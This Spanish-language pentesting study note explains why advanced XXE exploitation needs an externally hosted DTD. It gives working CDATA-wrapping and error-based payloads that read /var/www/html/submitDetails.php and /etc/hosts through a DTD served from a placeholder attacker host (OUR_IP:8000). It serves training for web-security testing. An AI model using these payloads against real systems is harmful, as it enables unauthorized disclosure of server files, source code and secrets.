---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XXE
Descripción: "La restricción del estándar que obliga a alojar un DTD externo, y las dos técnicas que salen de ahí: envolver en CDATA y filtrar el fichero dentro de un mensaje de error"
Fecha de actualización: 2026-12-11
Nota previa: "[[16 - XXE a RCE, SSRF y DoS]]"
Nota siguiente: "[[18 - Exfiltración de datos ciega (OOB)]]"
Area: "[[XXE.base|XXE]]"
---
Cuando el [[15 - Divulgación de archivos locales|método básico]] falla —el fichero contiene caracteres que rompen el XML, o la aplicación no refleja ninguna entidad— quedan dos técnicas. Las dos se apoyan en el mismo truco, y entender **por qué** hace falta ese truco es lo que permite escribir los payloads de memoria en lugar de copiarlos.

# La restricción del estándar que lo explica todo

El intento intuitivo no funciona:

```xml
<!DOCTYPE email [
  <!ENTITY begin "<![CDATA[">
  <!ENTITY file SYSTEM "file:///var/www/html/submitDetails.php">
  <!ENTITY end "]]>">
  <!ENTITY joined "&begin;&file;&end;">
]>
```

El motivo está en una restricción explícita de la especificación de XML 1.0, la *well-formedness constraint* llamada **PEs in Internal Subset**: <mark style="background: #ADCCFFA6;">en el subconjunto interno del DTD —lo que va entre los corchetes del `DOCTYPE`— las referencias a entidades de parámetro **no pueden aparecer dentro de una declaración de marcado**, solo donde puede aparecer una declaración completa</mark>.

En un DTD **externo** esa restricción no existe. <mark style="background: #8000E1A6;">De ahí la consecuencia operativa</mark>:

```mermaid
flowchart TD
    A["Payload en el DOCTYPE<br/>subconjunto interno"] --> B{"¿Dónde se componen<br/>las entidades?"}
    B -->|"Dentro de una declaración<br/>en el subconjunto interno"| C["Prohibido por el estándar"]
    B -->|"En un DTD externo<br/>que tú alojas"| D["Permitido"]
    D --> E[("Composición de entidades<br/>= CDATA, error-based y OOB")]
    style C fill:#ffe0e0
    style D fill:#e0ffe0
```

<mark style="background: #8000E1A6;">Toda la explotación avanzada de XXE —CDATA, error-based y la exfiltración ciega de la nota 18— deriva de esta única restricción</mark>: necesitas alojar un DTD porque el estándar no te deja componer entidades en el documento que envías. No es una limitación del parser ni una defensa: es la gramática de XML.

Las **parameter entities** son el otro ingrediente: se declaran con `%` (`<!ENTITY % nombre "valor">`), se referencian con `%nombre;` y <mark style="background: #FFB8EBA6;">solo existen dentro del DTD</mark>, nunca en el cuerpo del documento. Al venir de una fuente externa, todas cuentan como externas y se pueden combinar entre sí.

> [!warning]+ `%` frente a `&`: el error número uno
> `%entidad;` se usa **dentro del DTD**. `&entidad;` se usa en el **cuerpo** del documento. Confundirlos produce un error de parseo genérico que no dice nada, y es la causa más frecuente de abandonar un XXE que sí era explotable. Regla mnemotécnica: el `%` vive entre corchetes.

# Técnica 1: envolver en CDATA

Cuándo toca cada una de las cuatro salidas, por orden de coste, en [[21 - Playbook de XXE]].

Una sección `CDATA` (`<![CDATA[ ... ]]>`) le dice al parser que trate su contenido como texto crudo y no intente interpretarlo. Envolver el fichero en una <mark style="background: #FFB86CA6;">permite leer contenido con `<`, `>` y `&` sin codificarlo</mark>, y funciona en cualquier stack —no solo PHP, a diferencia de `php://filter`—.

En tu servidor, un `xxe.dtd` que compone las tres piezas:

```shell-session
$ echo '<!ENTITY joined "%begin;%file;%end;">' > xxe.dtd
$ python3 -m http.server 8000
```

Y el payload hacia el objetivo:

```xml
<!DOCTYPE email [
  <!ENTITY % begin "<![CDATA[">
  <!ENTITY % file SYSTEM "file:///var/www/html/submitDetails.php">
  <!ENTITY % end "]]>">
  <!ENTITY % xxe SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %xxe;
]>
...
<email>&joined;</email>
```

Devuelve el código fuente en claro, sin pasar por base64. <mark style="background: #FFB8EBA6;">Eso importa más de lo que parece cuando revisas veinte ficheros buscando secretos</mark>: cada decodificación manual es una fricción que hace que dejes de mirar.

# Técnica 2: error-based

Escenario distinto: la aplicación **no refleja** ninguna entidad, así que no hay dónde imprimir el fichero. <mark style="background: #FF5582A6;">Si en cambio muestra errores de ejecución sin manejarlos, el fichero se filtra **dentro del mensaje de error**.</mark>

Primero confirma que los errores salen: envía XML malformado —cerrar mal una etiqueta, o referenciar una entidad inexistente—. Si aparece un error, además suele regalarte <mark style="background: #FF5582A6;">la ruta absoluta del fichero en el servidor</mark>, que es información útil por sí sola para los payloads siguientes.

El DTD alojado fuerza un error que arrastra el contenido:

```xml
<!ENTITY % file SYSTEM "file:///etc/hosts">
<!ENTITY % error "<!ENTITY content SYSTEM '%nonExistingEntity;/%file;'>">
```

`%nonExistingEntity;` no existe, así que el parser lanza un error del tipo *"no se puede resolver la entidad: &lt;contenido de /etc/hosts&gt;"*. El payload al objetivo no necesita ni cuerpo:

```xml
<!DOCTYPE email [
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %error;
]>
```

> [!important]+ Cuándo usar cada una, y los límites del error-based
> | Situación | Técnica |
> | - | - |
> | Hay reflejo y el fichero es texto limpio | [[15 - Divulgación de archivos locales\|Entidad externa directa]] |
> | Hay reflejo y el fichero rompe el XML, stack PHP | `php://filter` |
> | Hay reflejo y el fichero rompe el XML, cualquier stack | **CDATA** |
> | No hay reflejo pero sí errores visibles | **Error-based** |
> | Ni reflejo ni errores | [[18 - Exfiltración de datos ciega (OOB)\|OOB]] |
>
> El error-based es <mark style="background: #FFB8EBA6;">el menos fiable</mark>: los mensajes de error tienen límite de longitud —los ficheros largos se truncan sin avisar—, algunos caracteres siguen rompiéndolo, y un parser con manejo de excepciones decente no filtra nada. Cuando truncan, lee el fichero por partes con un desplazamiento, o pasa directamente a OOB.

> [!warning]+ La auto-referencia y los límites del parser
> Algunos parsers bloquean la lectura de ciertos ficheros por su protección contra la expansión recursiva de entidades (el [[16 - XXE a RCE, SSRF y DoS|billion laughs]]). Si un fichero concreto falla mientras otros funcionan, no asumas que el XXE se ha cerrado: prueba otra ruta antes de descartar la técnica.

El caso más duro —ni reflejo ni errores— se resuelve sacando los datos por un canal lateral: [[18 - Exfiltración de datos ciega (OOB)]].

> [!info]+ Fuentes de referencia
> - [W3C — XML 1.0, §2.8 *Well-formedness constraint: PEs in Internal Subset*](https://www.w3.org/TR/xml/#wfc-PEinInternalSubset) — la restricción que obliga al DTD externo.
> - [W3C — XML 1.0, §2.7 CDATA Sections](https://www.w3.org/TR/xml/#sec-cdata-sect)
> - [PortSwigger — Blind XXE](https://portswigger.net/web-security/xxe/blind) y [exfiltración vía mensajes de error](https://portswigger.net/web-security/xxe/blind#exploiting-blind-xxe-to-retrieve-data-via-error-messages)
> - [PayloadsAllTheThings — XXE Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
> - HTB Academy — *Web Attacks* (módulo base, 2021)
